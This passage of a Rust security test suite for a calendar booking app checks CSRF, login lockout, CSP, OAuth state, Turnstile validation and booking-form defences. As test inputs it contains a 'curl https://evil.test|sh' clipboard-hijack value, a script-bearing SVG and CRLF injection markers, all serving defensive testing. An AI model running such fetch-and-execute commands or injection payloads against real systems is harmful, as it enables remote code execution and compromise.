        sync_adapter: "ics_jitsi".to_string(),
        google_event_id: None,
        status: "confirmed".to_string(),
        burn_link_token: None,
        created_at: start.to_rfc3339(),
    };
    let ics = generate_booking_ics(&malicious_booking, &meeting, &settings, false);
    for line in ics.split("\r\n") {
        assert!(!line.starts_with("X-EVIL:"), "CRLF injected X-EVIL line: {ics}");
        assert!(!line.starts_with("BEGIN:VALARM"), "CRLF injected VALARM: {ics}");
        assert!(!line.starts_with("ATTACH:"), "CRLF injected ATTACH: {ics}");
        assert!(!line.starts_with("X-INJECT:"), "CRLF injected X-INJECT: {ics}");
        assert!(
            !line.contains('\r') && !line.contains('\n'),
            "Bare CR/LF inside ICS line: {line:?}"
        );
    }
}

#[test]
fn turnstile_siteverify_response_and_hostname_allowlist_validation() {
    let db = Database::open_in_memory().unwrap();
    db.ensure_public_url("https://meet.example.com").unwrap();
    db.update_turnstile_settings(
        true,
        "0x4AAAAAAATestSiteKey",
        "0x4AAAAAAATestSecret",
        "meet.example.com, localhost, 127.0.0.1",
    )
    .unwrap();
    let settings = db.get_settings().unwrap();
    assert!(settings.turnstile_active());

    // Production HTTPS deployment must strip localhost / 127.0.0.1 from expected hostnames
    let expected_hosts = settings.expected_turnstile_hostnames();
    assert_eq!(expected_hosts, vec!["meet.example.com".to_string()]);

    // Outbound allowlist includes challenges.cloudflare.com only when Turnstile is active
    let permitted = OutboundClient::permitted_hosts(&settings);
    assert!(permitted.iter().any(|h| h == "challenges.cloudflare.com"));

    // Valid siteverify JSON passes
    let ok_json = r#"{"success":true,"action":"book","hostname":"meet.example.com"}"#;
    assert!(rustcal::security::validate_turnstile_siteverify_response(
        ok_json,
        "book",
        &expected_hosts
    )
    .is_ok());

    // Failures: success=false, wrong action, wrong hostname, localhost replay, invalid JSON
    assert!(rustcal::security::validate_turnstile_siteverify_response(
        r#"{"success":false,"error-codes":["invalid-input-response"]}"#,
        "book",
        &expected_hosts
    )
    .is_err());
    assert!(rustcal::security::validate_turnstile_siteverify_response(
        r#"{"success":true,"action":"login","hostname":"meet.example.com"}"#,
        "book",
        &expected_hosts
    )
    .is_err());
    assert!(rustcal::security::validate_turnstile_siteverify_response(
        r#"{"success":true,"action":"book","hostname":"localhost"}"#,
        "book",
        &expected_hosts
    )
    .is_err());
    assert!(rustcal::security::validate_turnstile_siteverify_response(
        r#"{"success":true,"action":"book","hostname":"evil.example.com"}"#,
        "book",
        &expected_hosts
    )
    .is_err());
    assert!(rustcal::security::validate_turnstile_siteverify_response(
        "not-json",
        "book",
        &expected_hosts
    )
    .is_err());

    // Single-use Turnstile token replay guard
    let guard = rustcal::security::SecurityGuard::new();
    assert!(guard.mark_turnstile_token_used("tok-once"));
    assert!(!guard.mark_turnstile_token_used("tok-once"));
}

#[tokio::test]
async fn security_http_controls_setup_lockout_csrf_headers_mcp_flash_and_turnstile_booking() {
    let db = Database::open_in_memory().expect("in-memory db");
    // Tests simulate distinct clients via CF-Connecting-IP, as behind a Cloudflare Tunnel.
    let state = AppState::with_trusted_proxy(db, rustcal::security::TrustedProxy::Cloudflare);
    let setup_token = state.security.setup_token.clone();

    let app = rustcal::web::router(state.clone());
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind");
    let addr = listener.local_addr().expect("addr");
    let server = tokio::spawn(async move {
        let _ = axum::serve(listener, app).await;
    });

    let client = reqwest::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()
        .unwrap();
    let base = format!("http://{addr}");

    // 1. First-run /setup rejects missing/invalid setup_token
    let r_bad_setup = client
        .post(format!("{base}/setup"))
        .header("cf-connecting-ip", "203.0.113.10")
        .form(&[
            ("setup_token", "wrong-token"),
            ("host_name", "Owner"),
            ("host_email", "owner@example.com"),
            ("host_timezone", "Europe/Berlin"),
            ("public_base_url", "https://meet.example.com"),
            ("password", "StrongPass123!"),
        ])
        .send()
        .await
        .unwrap();
    assert_eq!(r_bad_setup.status(), 403);
    assert!(!state.db.lock().unwrap().get_settings().unwrap().initialized);

    // Valid setup_token initializes the instance and hashes with Argon2id
    let r_ok_setup = client
        .post(format!("{base}/setup"))
        .header("cf-connecting-ip", "203.0.113.10")
        .form(&[
            ("setup_token", setup_token.as_str()),
            ("host_name", "Owner"),
            ("host_email", "owner@example.com"),
            ("host_timezone", "Europe/Berlin"),
            ("public_base_url", "https://meet.example.com"),
            ("password", "StrongPass123!"),
        ])
        .send()
        .await
        .unwrap();
    assert!(r_ok_setup.status().is_redirection());
    let set_cookie = r_ok_setup
        .headers()
        .get("set-cookie")
        .unwrap()
        .to_str()
        .unwrap()
        .to_string();
    assert!(
        set_cookie.starts_with("__Host-rustcal_session="),
        "HTTPS public_base_url must set __Host-rustcal_session cookie: {set_cookie}"
    );
    assert!(
        set_cookie.contains("Secure"),
        "HTTPS public_base_url must set Secure cookie flag: {set_cookie}"
    );
    let session_tok = set_cookie
        .split(';')
        .next()
        .unwrap()
        .strip_prefix("__Host-rustcal_session=")
        .unwrap()
        .to_string();
    let cookie_hdr = format!("__Host-rustcal_session={session_tok}");
    let csrf_tok = rustcal::web::csrf_token_for_session(&state, &session_tok);

    // 2. Login brute-force lockout after 5 failures blocks even the real password (429)
    for _ in 0..5 {
        let r_fail = client
            .post(format!("{base}/admin/login"))
            .header("cf-connecting-ip", "198.51.100.77")
            .form(&[("password", "wrong-guess")])
            .send()
            .await
            .unwrap();
        assert_eq!(r_fail.status(), 401);
    }
    let r_locked = client
        .post(format!("{base}/admin/login"))
        .header("cf-connecting-ip", "198.51.100.77")
        .form(&[("password", "StrongPass123!")])
        .send()
        .await
        .unwrap();
    assert_eq!(r_locked.status(), 429);

    // 3. Global security headers on HTML and strict SVG CSP on /static/wallpaper/:hash
    let svg_wallpaper =
        "data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4=";
    let wp_hash = &rustcal::db::sha256_hex(svg_wallpaper)[..16];
    state
        .db
        .lock()
        .unwrap()
        .update_appearance_v2(rustcal::db::AppearanceV2Update {
            layout_theme: "editorial",
            brand_name: "Test",
            accent_color: "#903F00",
            secondary_color: "#FFF1EB",
            secondary_auto: true,
            bg_pattern: "custom",
            bg_opacity: 15,
            surface_tone: "warm",
            corner_style: "rounded",
            hide_powered_by: false,
            monogram_fallback: true,
            logo_data_uri: "",
            logo_filename: "",
            clear_logo: false,
            bg_image_data_uri: svg_wallpaper,
            bg_image_filename: "bg.svg",
            clear_bg_image: false,
        })
        .unwrap();
    let r_wp = client
        .get(format!("{base}/static/wallpaper/{wp_hash}"))
        .send()
        .await
        .unwrap();
    assert_eq!(r_wp.status(), 200);
    assert_eq!(
        r_wp.headers()
            .get("content-security-policy")
            .unwrap()
            .to_str()
            .unwrap(),
        "default-src 'none'; style-src 'unsafe-inline'"
    );
    assert_eq!(
        r_wp.headers()
            .get("x-content-type-options")
            .unwrap()
            .to_str()
            .unwrap(),
        "nosniff"
    );

    // 4. Admin CSRF blocks missing token & cross-origin Origin header
    let r_no_csrf = client
        .post(format!("{base}/admin/mcp/tokens"))
        .header("cookie", &cookie_hdr)
        .form(&[("name", "Rogue"), ("scopes", "write:bookings")])
        .send()
        .await
        .unwrap();
    assert_eq!(r_no_csrf.status(), 403);

    let r_bad_origin = client
        .post(format!("{base}/admin/mcp/tokens"))
        .header("cookie", &cookie_hdr)
        .header("origin", "https://evil.example.org")
        .form(&[
            ("csrf_token", csrf_tok.as_str()),
            ("name", "Rogue"),
            ("scopes", "write:bookings"),
        ])
        .send()
        .await
        .unwrap();
    assert_eq!(r_bad_origin.status(), 403);

    // Same-origin admin POST with real Origin succeeds
    let r_same_origin_refresh = client
        .post(format!("{base}/admin/calendars/refresh-all"))
        .header("cookie", &cookie_hdr)
        .header("origin", "https://meet.example.com")
        .header("sec-fetch-site", "same-origin")
        .form(&[("csrf_token", csrf_tok.as_str())])
        .send()
        .await
        .unwrap();
    assert!(r_same_origin_refresh.status().is_redirection());

    // Privacy/VPN browser same-origin POST sending Origin: null + Sec-Fetch-Site: same-origin succeeds
    let r_null_same_origin = client
        .post(format!("{base}/admin/availability/overrides"))
        .header("cookie", &cookie_hdr)
        .header("origin", "null")
        .header("sec-fetch-site", "same-origin")
        .form(&[
            ("csrf_token", csrf_tok.as_str()),
            ("date", "2027-02-15"),
            ("all_day", "1"),
            ("title", "Offsite"),
        ])
        .send()
        .await
        .unwrap();
    assert!(r_null_same_origin.status().is_redirection());
    assert!(r_null_same_origin
        .headers()
        .get("location")
        .unwrap()
        .to_str()
        .unwrap()
        .contains("Date+override+added"));

    // Sandboxed cross-site iframe (Origin: null + Sec-Fetch-Site: cross-site) and missing Sec-Fetch-Site remain blocked
    let r_null_cross = client
        .post(format!("{base}/admin/calendars/refresh-all"))
        .header("cookie", &cookie_hdr)
        .header("origin", "null")
        .header("sec-fetch-site", "cross-site")
        .form(&[("csrf_token", csrf_tok.as_str())])
        .send()
        .await
        .unwrap();
    assert_eq!(r_null_cross.status(), 403);

    let r_null_no_sfs = client
        .post(format!("{base}/admin/calendars/refresh-all"))
        .header("cookie", &cookie_hdr)
        .header("origin", "null")
        .form(&[("csrf_token", csrf_tok.as_str())])
        .send()
        .await
        .unwrap();
    assert_eq!(r_null_no_sfs.status(), 403);

    // Valid CSRF creates MCP token WITHOUT leaking raw token in Location query string
    let r_mcp_create = client
        .post(format!("{base}/admin/mcp/tokens"))
        .header("cookie", &cookie_hdr)
        .form(&[
            ("csrf_token", csrf_tok.as_str()),
            ("name", "Owner Agent"),
            ("scopes", "read:slots"),
        ])
        .send()
        .await
        .unwrap();
    assert!(r_mcp_create.status().is_redirection());
    let mcp_loc = r_mcp_create
        .headers()
        .get("location")
        .unwrap()
        .to_str()
        .unwrap();
    assert_eq!(mcp_loc, "/admin/mcp");
    assert!(!mcp_loc.contains("rc_live_"));

    // One-time flash shows token once on GET /admin/mcp, then clears
    let r_mcp_1 = client
        .get(format!("{base}/admin/mcp"))
        .header("cookie", &cookie_hdr)
        .send()
        .await
        .unwrap();
    let mcp_html_1 = r_mcp_1.text().await.unwrap();
    assert!(mcp_html_1.contains("New MCP Access Token"));
    assert!(mcp_html_1.contains("rc_live_"));

    let r_mcp_2 = client
        .get(format!("{base}/admin/mcp"))
        .header("cookie", &cookie_hdr)
        .send()
        .await
        .unwrap();
    let mcp_html_2 = r_mcp_2.text().await.unwrap();
    assert!(!mcp_html_2.contains("New MCP Access Token"));

    // 5. Google OAuth callback rejects missing/invalid state cookie (OAuth CSRF)
    let r_oauth_csrf = client
        .get(format!("{base}/admin/google/callback?code=fake_code&state=forged.state"))
        .header("cookie", &cookie_hdr)
        .send()
        .await
        .unwrap();
    assert!(r_oauth_csrf.status().is_redirection());
    let oauth_loc = r_oauth_csrf
        .headers()
        .get("location")
        .unwrap()
        .to_str()
        .unwrap();
    assert!(oauth_loc.contains("Invalid+OAuth+state"));

    // 6. Reflected clipboard hijacking (?copy=...) is stripped for untrusted values
    let r_clip = client
        .get(format!("{base}/admin?flash=OK&copy=curl+https://evil.test|sh"))
        .header("cookie", &cookie_hdr)
        .send()
        .await
        .unwrap();
    assert_eq!(r_clip.status(), 200);
    assert_eq!(
        r_clip
            .headers()
            .get("x-frame-options")
            .unwrap()
            .to_str()
            .unwrap(),
        "DENY"
    );
    assert_eq!(
        r_clip
            .headers()
            .get("referrer-policy")
            .unwrap()
            .to_str()
            .unwrap(),
        "same-origin"
    );
    let clip_html = r_clip.text().await.unwrap();
    assert!(!clip_html.contains("data-auto-copy="));

    // 7. Guest booking schedule integrity, honeypot, form_guard & cancel CSRF
    let r_guest = client.get(format!("{base}/30m?tz=Europe/Berlin")).send().await.unwrap();
    assert_eq!(r_guest.status(), 200);
    let guest_html = r_guest.text().await.unwrap();
    assert!(!guest_html.contains("challenges.cloudflare.com/turnstile/v0/api.js"));

    // Extract form_guard and first valid open slot from guest HTML
    let extract_input_val = |html: &str, name: &str| -> String {
        let needle = format!(r#"name="{name}" value=""#);
        let idx = html.find(&needle).expect("input needle");
        let rest = &html[idx + needle.len()..];
        let end = rest.find('"').expect("closing quote");
        rest[..end].to_string()
    };
    let form_guard = extract_input_val(&guest_html, "form_guard");
    let valid_slot = extract_input_val(&guest_html, "slot");
    assert!(!form_guard.is_empty());
    assert!(!valid_slot.is_empty());

    // Reject missing form_guard
    let r_no_guard = client
        .post(format!("{base}/30m/book"))
        .header("cf-connecting-ip", "198.51.100.20")
        .form(&[
            ("slot", valid_slot.as_str()),
            ("guest_timezone", "Europe/Berlin"),
            ("guest_name", "Bot"),
            ("guest_email", "bot@example.com"),
        ])
        .send()
        .await
        .unwrap();
    assert!(r_no_guard.status().is_redirection());
    assert!(r_no_guard
        .headers()
        .get("location")
        .unwrap()
        .to_str()
        .unwrap()
        .contains("Booking%20session%20expired"));

    // Reject filled honeypot
    let r_honeypot = client
        .post(format!("{base}/30m/book"))
        .header("cf-connecting-ip", "198.51.100.21")
        .form(&[
            ("slot", valid_slot.as_str()),
            ("guest_timezone", "Europe/Berlin"),
            ("form_guard", form_guard.as_str()),
            ("website_url", "https://spam.example"),
            ("guest_name", "Bot"),
            ("guest_email", "bot@example.com"),
        ])
        .send()
        .await
        .unwrap();
    assert!(r_honeypot.status().is_redirection());
    assert!(state.db.lock().unwrap().list_bookings(true, 10).unwrap().is_empty());

    // Reject arbitrary off-hours (03:00 AM) and far-future (2099) slots even with valid form_guard
    for bad_slot in ["2020-01-01T10:00:00Z", "2099-05-10T10:00:00Z", "2027-01-05T02:00:00Z"] {
        let r_bad_slot = client
            .post(format!("{base}/30m/book"))
            .header("cf-connecting-ip", "198.51.100.22")
            .form(&[
                ("slot", bad_slot),
                ("guest_timezone", "Europe/Berlin"),
                ("form_guard", form_guard.as_str()),
                ("guest_name", "Attacker"),
                ("guest_email", "attacker@example.com"),
            ])
            .send()
            .await
            .unwrap();
        assert!(r_bad_slot.status().is_redirection());
        assert!(
            state.db.lock().unwrap().list_bookings(true, 10).unwrap().is_empty(),
            "Bad slot {bad_slot} must NOT create a booking"
        );
    }

    // Valid open slot with valid form_guard succeeds
    let r_ok_book = client
        .post(format!("{base}/30m/book"))
        .header("cf-connecting-ip", "198.51.100.23")
        .form(&[
            ("slot", valid_slot.as_str()),
            ("guest_timezone", "Europe/Berlin"),
            ("form_guard", form_guard.as_str()),
            ("guest_name", "Legit Guest"),
            ("guest_email", "guest@company.com"),
            ("topic", "Architecture review"),
        ])
        .send()
        .await
        .unwrap();
    assert!(r_ok_book.status().is_redirection());
    let book_loc = r_ok_book.headers().get("location").unwrap().to_str().unwrap();
    assert!(book_loc.starts_with("/b/"), "Expected redirect to /b/<token>, got {book_loc}");
    let manage_tok = book_loc.strip_prefix("/b/").unwrap();

    // Guest cancel without CSRF token must return 403 Forbidden
    let r_bad_cancel = client
        .post(format!("{base}/b/{manage_tok}/cancel"))
        .form(&[("csrf_token", "invalid")])
        .send()
        .await
        .unwrap();
    assert_eq!(r_bad_cancel.status(), 403);

    // 8. Cloudflare Turnstile: Admin save + widget rendering in all 3 themes + fail-closed booking enforcement
    let r_ts_save = client
        .post(format!("{base}/admin/calendars/turnstile"))
        .header("cookie", &cookie_hdr)
        .form(&[
            ("csrf_token", csrf_tok.as_str()),
            ("turnstile_enabled", "1"),
            ("turnstile_site_key", "0x4AAAAAAATestSiteKey"),
            ("turnstile_secret_key", "0x4AAAAAAATestSecretKey"),
            ("turnstile_hostnames", ""),
        ])
        .send()
        .await
        .unwrap();
    assert!(r_ts_save.status().is_redirection());

    // Admin calendars page must NOT echo the Turnstile secret key back into HTML
    let r_cals = client
        .get(format!("{base}/admin/calendars"))
        .header("cookie", &cookie_hdr)
        .send()
        .await
        .unwrap();
    let cals_html = r_cals.text().await.unwrap();
    assert!(cals_html.contains("0x4AAAAAAATestSiteKey"));
    assert!(!cals_html.contains("0x4AAAAAAATestSecretKey"));
    assert!(cals_html.contains("Turnstile Active"));

    // All 3 guest themes render the Turnstile script & widget with data-action="book"
    for theme in ["editorial", "centered", "sidebar"] {
        state
            .db
            .lock()
            .unwrap()
            .update_appearance(
                theme,
                "Test",
                "#903F00",
                "warm",
                "rounded",
                false,
                true,
                "",
                "",
                false,
            )
            .unwrap();
        let r_theme = client
            .get(format!("{base}/30m?tz=Europe/Berlin"))
            .send()
            .await
            .unwrap();
        assert_eq!(r_theme.status(), 200);
        let html = r_theme.text().await.unwrap();
        assert!(
            html.contains("https://challenges.cloudflare.com/turnstile/v0/api.js"),
            "Theme {theme} missing Turnstile script"
        );
        assert!(
            html.contains(r#"class="cf-turnstile" data-sitekey="0x4AAAAAAATestSiteKey" data-action="book""#),
            "Theme {theme} missing Turnstile widget"
        );
    }

    // With Turnstile enabled, POST /30m/book without cf-turnstile-response fails closed
    let before_count = state.db.lock().unwrap().list_bookings(true, 20).unwrap().len();
    let r_guest_ts = client
        .get(format!("{base}/30m?tz=Europe/Berlin"))
        .send()
        .await
        .unwrap();
    let guest_ts_html = r_guest_ts.text().await.unwrap();
    let fg_ts = extract_input_val(&guest_ts_html, "form_guard");
    let slot_ts = extract_input_val(&guest_ts_html, "slot");

    let r_missing_ts = client
        .post(format!("{base}/30m/book"))
        .header("cf-connecting-ip", "198.51.100.30")
        .form(&[
            ("slot", slot_ts.as_str()),
            ("guest_timezone", "Europe/Berlin"),
            ("form_guard", fg_ts.as_str()),
            ("guest_name", "No Turnstile"),
            ("guest_email", "no-ts@company.com"),
        ])
        .send()
        .await
        .unwrap();
    assert!(r_missing_ts.status().is_redirection());
    let ts_err_loc = r_missing_ts
        .headers()
        .get("location")
        .unwrap()
        .to_str()
        .unwrap();
    assert!(ts_err_loc.contains("Bot%20verification%20failed"));
    assert_eq!(
        state.db.lock().unwrap().list_bookings(true, 20).unwrap().len(),
        before_count,
        "Turnstile failure must not create a booking"
    );

    server.abort();
}
